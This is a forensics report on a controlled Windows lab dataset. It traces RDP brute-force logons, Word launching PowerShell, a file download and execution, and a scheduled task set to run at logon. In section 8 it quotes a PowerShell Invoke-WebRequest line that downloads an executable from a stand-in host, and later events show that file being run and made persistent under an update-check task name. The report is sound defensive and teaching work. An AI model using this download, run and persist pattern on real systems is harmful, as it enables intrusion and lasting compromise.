# Windows Forensics Investigation Report

## 1. Executive Summary

This report documents analysis of a controlled educational Windows forensic dataset. It is not a production incident and does not demonstrate that a real attacker or real compromise existed.

Seventeen events were reviewed manually and then processed with a Python analyzer. The evidence shows five failed RemoteInteractive logons against `administrator` from one controlled source, followed by a successful logon for the same source and account. Later records show Word launching PowerShell, PowerShell downloading and executing a file, and creation of a scheduled task configured to run that file at logon.

Disposition: **True positive identification of simulated suspicious Windows activity within an authorized lab dataset.**

## 2. Evidence Source

The evidence source is `evidence/windows_events.log`, a text-formatted lab dataset containing exactly 17 records dated 2026-09-06. It includes authentication, process creation, PowerShell script-block, and scheduled-task events.

The source was analyzed as provided. No claim is made that it is a complete Windows host evidence collection.

## 3. Investigation Scope

The investigation covered:

- Event-ID frequency triage
- Successful and failed logon analysis
- RDP sequence correlation by account, source, logon type, and time
- Parent-child process review
- PowerShell script-block analysis
- Downloaded-file execution correlation
- Scheduled-task configuration review
- Administrator timeline reconstruction

Containment, eradication, recovery, malware analysis, and production response actions were outside scope and were not performed.

## 4. Initial Event-ID Triage

| Event ID | Description | Count |
| --- | --- | ---: |
| 4688 | New process created | 6 |
| 4625 | Failed logon | 5 |
| 4624 | Successful logon | 4 |
| 4104 | PowerShell script block executed/logged | 1 |
| 4698 | Scheduled task created | 1 |

The distribution identified authentication and process creation as the highest-volume evidence classes, with one PowerShell and one scheduled-task record requiring contextual review.

## 5. Authentication Analysis

Normal comparison context includes successful local interactive Logon Type 2 activity by MHMD at 19:00:01 and 19:30:05. A `backupsvc` network Logon Type 3 event from `192.168.1.20` at 19:20:03 precedes `services.exe` launching `backup.exe` at 19:21:44. These records were not classified as malicious.

The separate administrator sequence contains five failed Event ID 4625, Logon Type 10 events from `203.0.113.50`, then a successful Event ID 4624, Logon Type 10 event from the same source. Logon Type 10 is RemoteInteractive and is commonly associated with RDP.

## 6. RDP Brute-Force Finding

| Time | Event ID | Result | Account | Source | Logon type |
| --- | ---: | --- | --- | --- | ---: |
| 19:10:02 | 4625 | Failed | administrator | 203.0.113.50 | 10 |
| 19:10:08 | 4625 | Failed | administrator | 203.0.113.50 | 10 |
| 19:10:13 | 4625 | Failed | administrator | 203.0.113.50 | 10 |
| 19:10:18 | 4625 | Failed | administrator | 203.0.113.50 | 10 |
| 19:10:24 | 4625 | Failed | administrator | 203.0.113.50 | 10 |
| 19:10:31 | 4624 | Successful | administrator | 203.0.113.50 | 10 |

Assessment: five failed RDP logon attempts from the same source against the administrator account were followed seven seconds later by a successful RDP logon. Within the controlled lab dataset, this is consistent with possible RDP brute-force activity followed by a successful RDP logon. It does not prove real credential compromise, and the source IP is not attributed to a real attacker.

![Manual RDP investigation](../screenshots/manual-rdp-bruteforce-investigation.png)

## 7. Process Execution Analysis

The relevant Event ID 4688 records form this sequence:

| Time | Account | Parent | Process |
| --- | --- | --- | --- |
| 19:11:02 | administrator | `explorer.exe` | `WINWORD.EXE` |
| 19:11:18 | administrator | `WINWORD.EXE` | `powershell.exe` |
| 19:11:29 | administrator | `powershell.exe` | `C:\Users\Public\file.exe` |

Word launching PowerShell is suspicious in the context of the nearby RDP, download, execution, and scheduled-task events. This parent-child relationship is not always malicious by itself.

Normal comparison processes—Chrome and Notepad launched by Explorer, and `backup.exe` launched by Services—were not classified as malicious.

## 8. PowerShell Analysis

At 19:11:20, Event ID 4104 records the following controlled script block:

```powershell
Invoke-WebRequest http://example.test/file.exe -OutFile C:\Users\Public\file.exe
```

The evidence indicates that PowerShell used `Invoke-WebRequest` to retrieve the lab URL and save the result to `C:\Users\Public\file.exe`. The evidence does not establish that `example.test` was malicious or that the retrieved file was malware.

## 9. File Execution

At 19:11:29, Event ID 4688 records `powershell.exe` as the parent of `C:\Users\Public\file.exe` under `administrator`. This supports the conclusion that PowerShell launched the downloaded file. No file hash, content, signature, or behavioral evidence is available for classification.

## 10. Persistence Analysis

At 19:12:07, Event ID 4698 records creation of a scheduled task named `WindowsUpdateCheck` with:

- Program: `C:\Users\Public\file.exe`
- Trigger: `AtLogon`
- Account: `administrator`

In the context of this lab timeline, the task configuration is evidence of possible persistence. The dataset proves configuration of the `AtLogon` trigger; it does not show that the task ran after a reboot or future logon.

![Analyzer output showing correlation, PowerShell, scheduled task, and timeline](../screenshots/forensic-analyzer-persistence-timeline.png)

## 11. Forensic Timeline

| Time | Event |
| --- | --- |
| 19:10:02 | Failed RDP logon |
| 19:10:08 | Failed RDP logon |
| 19:10:13 | Failed RDP logon |
| 19:10:18 | Failed RDP logon |
| 19:10:24 | Failed RDP logon |
| 19:10:31 | Successful RDP logon |
| 19:11:02 | `WINWORD.EXE` started |
| 19:11:18 | `WINWORD.EXE` launched `powershell.exe` |
| 19:11:20 | PowerShell downloaded `file.exe` with `Invoke-WebRequest` |
| 19:11:29 | PowerShell launched `C:\Users\Public\file.exe` |
| 19:12:07 | `WindowsUpdateCheck` created to run the file at logon |

Sequence: repeated failed RDP attempts → successful RDP logon → Word execution → PowerShell execution → file download → file execution → scheduled-task configuration.

## 12. Analyst Assessment

The temporal and entity correlation across multiple event types supports a high-confidence identification of the simulated suspicious sequence within this lab. The conclusion is based on the combined evidence rather than any one event.

The appropriate scope of the finding is limited: the evidence indicates a possible RDP brute-force pattern, a suspicious process chain, controlled PowerShell download activity, file execution, and possible persistence configuration. It does not prove a real-world intrusion or characterize the file as malware.

## 13. Response Considerations

If comparable activity appeared in a real environment, reasonable next investigative steps would include validating the logon against authorized access, collecting native Windows event records and endpoint telemetry, retrieving full process command lines, hashing and safely analyzing the file, reviewing network connections, inspecting the scheduled task definition, and checking for related activity on other hosts.

These are considerations only. No containment or remediation actions were performed in this lab.

## 14. Limitations

- The dataset is controlled, small, and text-formatted rather than a native EVTX collection.
- Only the fields present in the 17 records were available.
- No logon IDs, host identifiers, file hashes, file contents, DNS records, packet data, or endpoint telemetry were provided.
- A successful RDP logon after failures is correlation evidence, not proof of actual credential compromise.
- The downloaded file was not analyzed and cannot be labeled malware.
- Scheduled-task creation demonstrates configuration, not survival across reboot or execution at a later logon.

## 15. Conclusion

Manual analysis first established the event counts and correlated the authentication, process, PowerShell, execution, and scheduled-task records. The Python analyzer then reproduced this focused triage and produced the preserved report output. The final disposition is a true positive identification of simulated suspicious Windows activity within an authorized lab dataset, with no claim of a real attacker, production compromise, or completed response action.
